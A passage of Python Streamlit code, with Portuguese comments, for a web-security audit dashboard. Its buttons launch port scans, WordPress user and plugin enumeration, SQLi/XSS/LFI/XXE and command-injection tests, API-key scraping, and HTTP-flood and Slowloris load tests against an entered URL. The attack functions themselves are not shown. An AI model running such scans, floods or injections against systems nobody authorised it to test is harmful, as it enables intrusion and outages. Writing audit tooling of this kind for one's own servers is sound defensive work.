                st.success("✅ Excelente! O servidor Apache não possui listagens de diretórios abertas e nenhum ficheiro de backup comum foi adivinhado.")


if btn_extrair_links:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info(f"🔄 A mapear hiperligações e a calcular tamanho total de ficheiros em `{url_input}`...")
            
            resultado_links = extrair_links_da_pagina(url_input)
            status_temp.empty()  # Limpa o carregamento azul
            
            st.subheader("🔗 Relatório Técnico: Hiperligações & Ficheiros Detetados")
            
            if not resultado_links["sucesso"]:
                st.error(resultado_links["dados"])
            else:
                lista_final = resultado_links["dados"]
                
                # Verifica se temos uma lista válida de dicionários
                if isinstance(lista_final, list) and len(lista_final) > 0 and isinstance(lista_final[0], dict):
                    st.success(f"✅ Verificação concluída! Foram detetados **{len(lista_final)}** links únicos.")
                    
                    # --- LÓGICA DE SOMA TOTAL DE DOWNLOADS ---
                    total_bytes_acumulado = 0
                    contagem_ficheiros = 0
                    
                    for item in lista_final:
                        # Se for um ficheiro e o tamanho não deu erro ou ficou oculto
                        if "Ficheiro" in item["tipo"] and "MB" in item["tamanho"]:
                            try:
                                # Extrai apenas o número do texto (ex: "15.42 MB" -> 15.42)
                                valor_mb = float(item["tamanho"].replace(" MB", ""))
                                total_bytes_acumulado += valor_mb * 1024 * 1024 # Converte de volta para bytes para somar com precisão
                                contagem_ficheiros += 1
                            except:
                                continue
                        elif "Ficheiro" in item["tipo"] and "KB" in item["tamanho"]:
                            try:
                                valor_kb = float(item["tamanho"].replace(" KB", ""))
                                total_bytes_acumulado += valor_kb * 1024
                                contagem_ficheiros += 1
                            except:
                                continue

                    # Converter o total acumulado para a unidade de leitura mais bonita
                    total_mb = total_bytes_acumulado / (1024 * 1024)
                    if total_mb >= 1024:
                        total_gb = total_mb / 1024
                        texto_total = f"{total_gb:.2f} GB"
                    else:
                        texto_total = f"{total_mb:.2f} MB"

                    # --- EXIBIÇÃO DA MÉTRICA DE TOTAL NO TOPO/FIM DO RELATÓRIO ---
                    st.metric(
                        label=f"📦 Peso Total Estimado de Downloads ({contagem_ficheiros} Ficheiros)", 
                        value=texto_total,
                        help="Soma de todos os arquivos (.zip, .pdf, .mp4, etc.) detetados nas hiperligações desta página."
                    )
                    st.divider()

                    # Converte os resultados num DataFrame do Pandas para mostrar a tabela
                    df_links = pd.DataFrame(lista_final)
                    df_links.columns = ["URL do Link", "Tipo de Recurso", "Tamanho do Download"]
                    
                    # Exibe a tabela na área principal
                    st.dataframe(df_links, use_container_width=True, hide_index=True)
                    
                    # Repete o total de forma discreta no final da tabela
                    st.markdown(f"📊 **Resumo da Página:** O download completo de todos os elementos listados requer um tráfego total de **`{texto_total}`** de rede.")
                else:
                    st.info("ℹ️ Nenhuma hiperligação válida foi detetada na página.")


if btn_net_udp:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A disparar pacotes UDP datagram contra as portas críticas de infraestrutura...")
            resultados_udp = verificar_portas_udp_criticas(url_input)
            status_temp.empty()
            st.subheader("📡 Relatório Técnico: Mapeamento de Portas UDP")
            for res in resultados_udp:
                if "✅" in res: st.success(res)
                else: st.warning(res)

if btn_net_v6:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A interrogar tabelas globais DNS à procura de registos AAAA...")
            resultados_v6 = auditar_suporte_ipv6(url_input)
            status_temp.empty()
            st.subheader("🧬 Relatório Técnico: Análise de Suporte IPv6")
            for res in resultados_v6:
                if "🚨" in res: st.error(res)
                elif "⚠️" in res: st.warning(res)
                elif "ℹ️" in res: st.info(res)
                else: st.success(res)

if btn_net_arp:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A interrogar a cache de vizinhos do Kernel do Linux via ARP...")
            resultados_arp = mapear_tabela_arp_linux()
            status_temp.empty()
            st.subheader("🖥️ Relatório Técnico: Mapeamento ARP e Vizinhos de Rede")
            if not resultados_arp:
                st.success("✅ Cache ARP limpa.")
            else:
                for res in resultados_arp:
                    if "ℹ️" in res: st.info(res)
                    else: st.code(res, language="text") # Imprime as mac-addresses de forma limpa como no terminal

if btn_net_trace:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A rastrear saltos de rede e pacotes ICMP/UDP...")
            resultados_trace = simular_traceroute(url_input)
            status_temp.empty()
            st.subheader("🗺️ Relatório Técnico: Mapeamento de Rota (Traceroute)")
            for res in resultados_trace:
                if "⚠️" in res: st.warning(res)
                else: st.code(res, language="text") # Mostra os saltos em formato de terminal limpo

if btn_net_dns:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A medir o tempo de resposta dos servidores DNS autoritários...")
            resultados_ndns = medir_latencia_dns(url_input)
            status_temp.empty()
            st.subheader("⚡ Relatório Técnico: Latência de Resolução DNS")
            for res in resultados_ndns:
                if "🚨" in res: st.error(res)
                elif "⚠️" in res: st.warning(res)
                else: st.success(res)

if btn_net_zip:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A testar cabeçalhos de codificação e algoritmos Gzip/Brotli...")
            resultados_nzip = auditar_compressao_web(url_input)
            status_temp.empty()
            st.subheader("🗜️ Relatório Técnico: Otimização e Compressão de Rede")
            for res in resultados_nzip:
                if "⚠️" in res: st.warning(res)
                else: st.success(res)

if btn_wp_install:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A testar acessibilidade aos scripts install.php e setup-config.php...")
            resultados_inst = verificar_arquivos_instalacao_wp(url_input)
            status_temp.empty()
            st.subheader("⚙️ Relatório Técnico: Ficheiros de Configuração e Instalação")
            for res in resultados_inst:
                if "🛑" in res: st.error(res)
                elif "⚠️" in res: st.warning(res)
                else: st.success(res)
if btn_wp_xml:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A escanear a raiz à procura de ficheiros estruturais .xml residuais...")
            resultados_xml = escanear_backups_xml_wp(url_input)
            status_temp.empty()
            st.subheader("📦 Relatório Técnico: Ficheiros de Cópia/Exportação XML")
            for res in resultados_xml:
                if "🛑" in res or "⚠️" in res: st.error(res)
                else: st.success(res)            

if btn_wp_theme:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A inspecionar o código-fonte e metadados do style.css do tema ativo...")
            resultados_th = mapear_tema_ativo_wp(url_input)
            status_temp.empty()
            st.subheader("🎨 Relatório Técnico: Enumeração de Temas e Versões")
            for res in resultados_th:
                if "⚠️" in res: st.warning(res)
                elif "ℹ️" in res: st.info(res)
                else: st.success(res)

if btn_wp_login:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A verificar a exposição das rotas de administração do WordPress...")
            resultados_login = verificar_exposicao_login_wp(url_input)
            status_temp.empty()
            st.subheader("🔑 Relatório Técnico: Exposição de Painéis Administrativos")
            for res in resultados_login:
                if "⚠️" in res: st.warning(res)
                else: st.success(res)

if btn_wp_logs:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:                
            status_temp = st.empty()
            status_temp.info("🔄 A varrer diretórios de desenvolvimento à procura de ficheiros debug.log...")
            resultados_logs = verificar_debug_logs_wp(url_input)
            status_temp.empty()
            st.subheader("📄 Relatório Técnico: Fuga de Logs de Depuração")
            for res in resultados_logs:
                if "🛑" in res: st.error(res)
                elif "⚠️" in res: st.warning(res)
                else: st.success(res)

if btn_wp_index:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:  
            status_temp = st.empty()
            status_temp.info("🔄 A testar se o Apache permite Directory Indexing na pasta de uploads...")
            resultados_index = verificar_indexacao_diretorios_wp(url_input)
            status_temp.empty()
            st.subheader("📂 Relatório Técnico: Indexação de Diretórios Ativa")
            for res in resultados_index:
                if "🛑" in res: st.error(res)
                elif "⚠️" in res: st.warning(res)
                else: st.success(res)

if btn_wp_users:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A interrogar a REST API do WordPress à procura de logins ativos...")
            resultados_wp = escanear_utilizadores_wordpress(url_input)
            status_temp.empty()
            st.subheader("🔎 Relatório Técnico: Enumeração de Utilizadores WordPress")
            for res in resultados_wp:
                if "🛑" in res: st.error(res)
                elif "⚠️" in res: st.warning(res)
                else: st.success(res)

if btn_wp_plugins: 
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A analisar assinaturas de caminhos do ecossistema de plugins...")
            resultados_pl = detetar_plugins_vulneraveis_wp(url_input)
            status_temp.empty()
            st.subheader("🔌 Relatório Técnico: Mapeamento de Plugins Ativos")
            for res in resultados_pl:
                if "⚠️" in res: st.warning(res)
                elif "ℹ️" in res: st.info(res)
                else: st.success(res)

if btn_wp_files: 
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A testar acessibilidade a ficheiros estruturais e XML-RPC...")
            resultados_fi = verificar_ficheiros_criticos_wp(url_input)
            status_temp.empty()
            st.subheader("📁 Relatório Técnico: Segurança de Configurações WordPress")
            for res in resultados_fi:
                if "🛑" in res: st.error(res)
                elif "⚠️" in res: st.warning(res)
                else: st.success(res)

if btn_flood: #teste de carga
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info(f"🔄 A injetar rajada de {volume_trafego} requisições simultâneas em segundo plano...")
            
            relatorio_flood = simular_http_flood(url_input, volume_trafego)
            
            status_temp.empty()  # Limpa o carregamento azul
            
            st.subheader("🌊 Relatório Técnico: Resiliência e Latência sob Carga")
            
            # --- NOVAS MÉTRICAS EM COLUNAS ---
            col_t1, col_t2, col_t3 = st.columns(3)
            with col_t1:
                st.metric(label="⏱️ Tempo Médio de Resposta", value=f"{relatorio_flood['media_ms']} ms")
            with col_t2: # Reutilizando col_t2
                st.metric(label="⚡ Resposta Mais Rápida", value=f"{relatorio_flood['melhor_ms']} ms")
            with col_t3:
                # Mostra o pior tempo (pico de stress)
                st.metric(label="🐢 Pior Resposta (Pico de Carga)", value=f"{relatorio_flood['pior_ms']} ms")
                
            st.divider()
            
            # Dados de integridade das conexões [1]
            st.write(f"**Total de Conexões Disparadas:** {relatorio_flood['total']}")
            col_f1, col_f2 = st.columns(2)
            with col_f1:
                st.success(f"Requisições Aceites: {relatorio_flood['sucessos']}")
            with col_f2:
                if relatorio_flood["falhas"] > 0:
                    st.error(f"Requisições Recusadas / Falhas: {relatorio_flood['falhas']}")
                else:
                    st.success("Nenhuma requisição falhou.")
            
            # Diagnóstico baseado no tempo de resposta e quedas
            if relatorio_flood["taxa_queda"] > 20 or relatorio_flood["media_ms"] > 1500:
                st.error(f"🚨 **Diagnóstico Crítico:** O servidor local `lavbella.localhost` ficou severamente lento ou instável (Média: {relatorio_flood['media_ms']}ms) sob estresse de {volume_trafego} conexões! Ative o Rate Limiting.")
            else:
                st.success("✅ **Diagnóstico Estável:** A infraestrutura local aguentou o pico de tráfego mantendo os tempos de resposta controlados.")

if btn_slowloris: #DDOS
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A simular abertura de sockets persistentes com envio lento de cabeçalhos...")
            
            # Executa o Slowloris simulado
            relatorio_slow = simular_slowloris_leve(url_input, conexoes_alvo=30)
            
            status_temp.empty()
            
            st.subheader("⏳ Relatório Técnico: Saturação de Threads (Slowloris)")
            st.write(f"**Sockets Conectados com Sucesso:** {relatorio_slow['conexoes_presas']} / 30")
            
            if relatorio_slow["vulneravel"]:
                st.error("🛑 **Vulnerabilidade Detetada:** O servidor local começou a recusar conexões legítimas enquanto as linhas estavam presas! O timeout de sockets persistentes está configurado com demasiada tolerância.")
            else:
                st.success("✅ **Servidor Protegido:** A infraestrutura fechou as conexões paradas de forma célere, mitigando a tentativa de esgotamento de sockets.")


if btn_whois:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            status_temp = st.empty()
            status_temp.info("🔄 A contactar servidores de registo e chaves de zona DNS...")
            
            # Executa a nossa função atualizada
            resultado_whois = consultar_registo_whois(url_input)
            
            status_temp.empty() # Apaga o banner azul de carregamento imediatamente
            
            st.subheader("📋 Relatório Técnico: Registo e Propriedade do Domínio")
            
            if resultado_whois.get("is_local"):
                # Exibe a mensagem de ambiente local
                st.info(resultado_whois["dados"])
            else:
                # Desenha o formato exato solicitado pelo utilizador em caixas organizadas
                col_w1, col_w2 = st.columns(2)
                
                with col_w1:
                    st.markdown("### 🏢 Entidade & Propriedade")
                    st.text_input("Registered to", value=resultado_whois["registered_to"], disabled=True)
                    st.text_input("Registered by", value=resultado_whois["registered_by"], disabled=True)
                    
                with col_w2:
                    st.markdown("### 📅 Linha do Tempo do Domínio")
                    st.text_input("Registered date", value=resultado_whois["registered_date"], disabled=True)
                    st.text_input("Last modified date", value=resultado_whois["last_modified"], disabled=True)




if btn_dns:
    with painel_auditoria_on_demand.container():

    # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            #Cria o espaço vazio dentro do próprio container do painel
            status_temp = st.empty()     

            status_temp.info("🔄 A processar auditoria profunda de DNS...")
            resultados_dns = auditoria_dns_avancada(url_input)

            #LIMPEZA: Apaga o aviso azul do ecrã antes de desenhar o resultado
            status_temp.empty()

            st.subheader("🔎 Relatório Técnico de DNS & Spoofing")
            for res in resultados_dns:
                if "❌" in res or "🛑" in res: st.error(res)
                elif "⚠️" in res: st.warning(res)
                else: st.success(res)

if btn_fuga:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            #Cria o espaço vazio dentro do próprio container do painel
            status_temp = st.empty()    

            status_temp.info("🔄 A varrer diretórios e banners de infraestrutura...")
            resultados_fuga = auditoria_infraestrutura_fuga(url_input)

            #LIMPEZA: Apaga o aviso azul do ecrã antes de desenhar o resultado
            status_temp.empty()

            st.subheader("📂 Relatório de Fuga de Informação & Infraestrutura")
            for res in resultados_fuga:
                if "🛑" in res: st.error(res)
                elif "ℹ️" in res: st.info(res)
                else: st.success(res)

if btn_reputacao:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            #Cria o espaço vazio dentro do próprio container do painel
            status_temp = st.empty()

            status_temp.info("🔄 A consultar bases de dados de reputação (Malware/Spam)...")

            resultados_rep = auditoria_reputacao_listas(url_input)

            #LIMPEZA: Apaga o aviso azul do ecrã antes de desenhar o resultado
            status_temp.empty()

            st.subheader("☣️ Análise de Reputação & Blacklists Globais")
            for res in resultados_rep:
                if "🛑" in res: st.error(res)
                else: st.success(res)


if btn_portas:
    with painel_auditoria_on_demand.container():
        
        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            #Cria o espaço vazio dentro do próprio container do painel
            status_temp = st.empty()

            status_temp.info("🔄 A verificar as 30 portas mais comuns na infraestrutura...")
            resultados_portas = verificar_portas_abertas(url_input)

            #LIMPEZA: Apaga o aviso azul do ecrã antes de desenhar o resultado
            status_temp.empty()

            st.subheader("🚪 Relatório de Portas de Rede Abertas")
            
            # Filtrar se existem portas administrativas críticas expostas
            portas = resultados_portas["portas"]
            
            if "Nenhuma" in portas[0]:
                st.success("✅ Excelente! Nenhuma das 30 portas comuns de risco está exposta publicamente.")
            else:
                for porta in portas:
                    if "SSH" in porta or "MySQL" in porta or "RDP" in porta or "SMB" in porta or "FTP" in porta:
                        st.error(f"🛑 CRÍTICO: Porta de infraestrutura aberta: {porta}. Risco de invasão ou força bruta!")
                    else:
                        st.warning(f"🔓 Porta aberta detetada: {porta}. Verifique se este serviço devia estar público.")

if btn_brechas:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:
            #Cria o espaço vazio dentro do próprio container do painel
            status_temp = st.empty()

            status_temp.info("🔄 A iniciar simulação controlada de ataques da Web (Modo Furtivo)...")
            
            # Invocamos a lógica de auditoria agressiva apenas sob comando manual
            resultados_ataques = simular_teste_vulnerabilidades(url_input)
            
            #LIMPEZA: Apaga o aviso azul do ecrã antes de desenhar o resultado
            status_temp.empty()

            st.subheader("💥 Relatório Técnico de Brechas & Exploração Web")
            
            if resultados_ataques["vulneravel"]:
                st.error(f"⚠️ Detetada(s) {resultados_ataques['total_brechas']} vulnerabilidade(s) exposta(s)!")
                for brecha in resultados_ataques["lista_brechas"]:
                    st.error(f"🛑 {brecha}")
            else:
                st.success("✅ Excelente! O site barrou com sucesso as tentativas rápidas de injeção SQLi, XSS e leitura de diretórios.")

if btn_lfi:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:          
            status_temp = st.empty()

            status_temp.info("🔄 A testar rotas e parâmetros contra vulnerabilidades de LFI...")

            resultados_lfi = testar_local_file_inclusion(url_input)

            status_temp.empty()

            st.subheader("📂 Relatório Técnico: Inclusão de Ficheiros Locais (LFI)")
            for res in resultados_lfi:
                if "🔥" in res or "🛑" in res: st.error(res)
                else: st.success(res)

if btn_cookies:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else:  
            status_temp = st.empty()
            status_temp.info("🔄 A analisar cabeçalhos HTTP e políticas de persistência de cookies...")
            resultados_cookies = auditar_seguranca_cookies_e_banners(url_input)
            status_temp.empty()
            st.subheader("🍪 Relatório Técnico: Segurança de Cookies & Fuga de Banners")
            for res in resultados_cookies:
                if "🛑" in res: st.error(res)
                elif "⚠️" in res: st.warning(res)
                elif "ℹ️" in res: st.info(res)
                else: st.success(res)

if btn_cmd_injection:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else: 
            status_temp = st.empty()
            # Passa o comando digitado na caixa de texto na mensagem informativa
            status_temp.info(f"🔄 A tentar injetar o comando `{comando_input}` via terminal do servidor...")
            
            # Executa o teste passando o URL e o comando da caixa de texto
            resultados_cmd = testar_command_injection(url_input, comando_input)
            
            status_temp.empty()  # Apaga a mensagem azul assim que termina
            
            st.subheader("💻 Relatório Técnico: Injeção de Comandos de Sistema")
            for res in resultados_cmd:
                if "🔥" in res: st.error(res)
                elif "ℹ️" in res: st.info(res)
                else: st.success(res)            

if btn_xxe:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else: 
            status_temp = st.empty()
            status_temp.info("🔄 A testar endpoints e rotas contra injeção de entidades XML (XXE)...")
            resultados_xxe = testar_xml_external_entity_xxe(url_input)
            status_temp.empty()
            st.subheader("☣️ Relatório Técnico: Injeção de Entidades Externas XML")
            for res in resultados_xxe:
                if "🔥" in res: st.error(res)
                else: st.success(res)

if btn_api_keys:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else: 
            status_temp = st.empty()
            status_temp.info("🔄 A analisar scripts públicos à procura de credenciais e chaves expostas...")
            resultados_api = escanear_chaves_api_expostas(url_input)
            status_temp.empty()
            st.subheader("🔑 Relatório Técnico: Fuga de Credenciais & Tokens de API")
            for res in resultados_api:
                if "🛑" in res: st.error(res)
                else: st.success(res)           

if btn_cve:
    with painel_auditoria_on_demand.container():

        # Validação de Segurança: Bloqueia se o monitor contínuo estiver a correr
        if st.session_state.executando:
            st.warning("⚠️ **Ação Bloqueada:** Por favor, clique em '⏹️ Parar' na barra lateral antes de iniciar uma auditoria de brechas manual.")
        else: 
            status_temp = st.empty()
            status_temp.info("🔄 A capturar banners de versão e a cruzar dados com registos de CVEs...")
            resultados_cve = analisar_cve_por_versao(url_input)
            status_temp.empty()
            st.subheader("🏷️ Relatório Técnico: Mapeamento de Vulnerabilidades Conhecidas (CVE)")
            for res in resultados_cve:
                if "🛑" in res: st.error(res)
                elif "⚠️" in res: st.warning(res)
                elif "ℹ️" in res: st.info(res)
                else: st.success(res)

# 7. LOOP DE MONITORIZAÇÃO CONTÍNUA
while st.session_state.executando:

    # Cria o componente visual de progresso que abre e fecha sozinho
    with monitor_execucao_placeholder.container():
        with st.status("🚀 A iniciar nova ronda de testes...", expanded=False) as status_painel:
            
            # Passamos o painel de status para dentro da função atualizar
            novo_resultado = analisar_site(url_input, status_painel, ultima_analise_memoria, seguir_redirecionamentos, validar_ssl_estrito)

            # Guarda o resultado atual na memória para a ronda seguinte
            ultima_analise_memoria = novo_resultado

            # Sinaliza que esta ronda terminou com sucesso no monitor
            label_modo = "Ronda Completa" if st.session_state.primeira_execucao else "Tempo de Resposta Atualizado"
            status_painel.update(label=f"✅ {label_modo} às {novo_resultado['data']}!", state="complete")

    # Gestão do Alarme Sonoro se o status for Offline
    if novo_resultado["status"] == "Offline":
        # Injeta um som de sirene em formato HTML5 com execução automática (autoplay)
        som_html = """
        <audio autoplay>
            <source src="https://google.com" type="audio/ogg">
        </audio>
        """
        alerta_som_placeholder.markdown(som_html, unsafe_allow_html=True)
    else:
        alerta_som_placeholder.empty()  # Silencia/Limpa se o site voltar a ficar Online

    # Guardar no ficheiro JSON acumulando histórico
    if os.path.exists(FICHEIRO_DADOS):
        with open(FICHEIRO_DADOS, "r", encoding="utf-8") as f:
            try:
                historico = json.load(f)
                if not isinstance(historico, list):
                    historico = []
            except json.JSONDecodeError:
                historico = []
    else:
        historico = []

    historico.append(novo_resultado)
    with open(FICHEIRO_DADOS, "w", encoding="utf-8") as f:
        json.dump(historico, f, indent=4, ensure_ascii=False)

    # Atualizar o painel e os gráficos imediatamente
    atualizar_interface_grafica()
    time.sleep(intervalo)
    monitor_execucao_placeholder.empty() # Limpa o monitor antigo para preparar o próximo ciclo

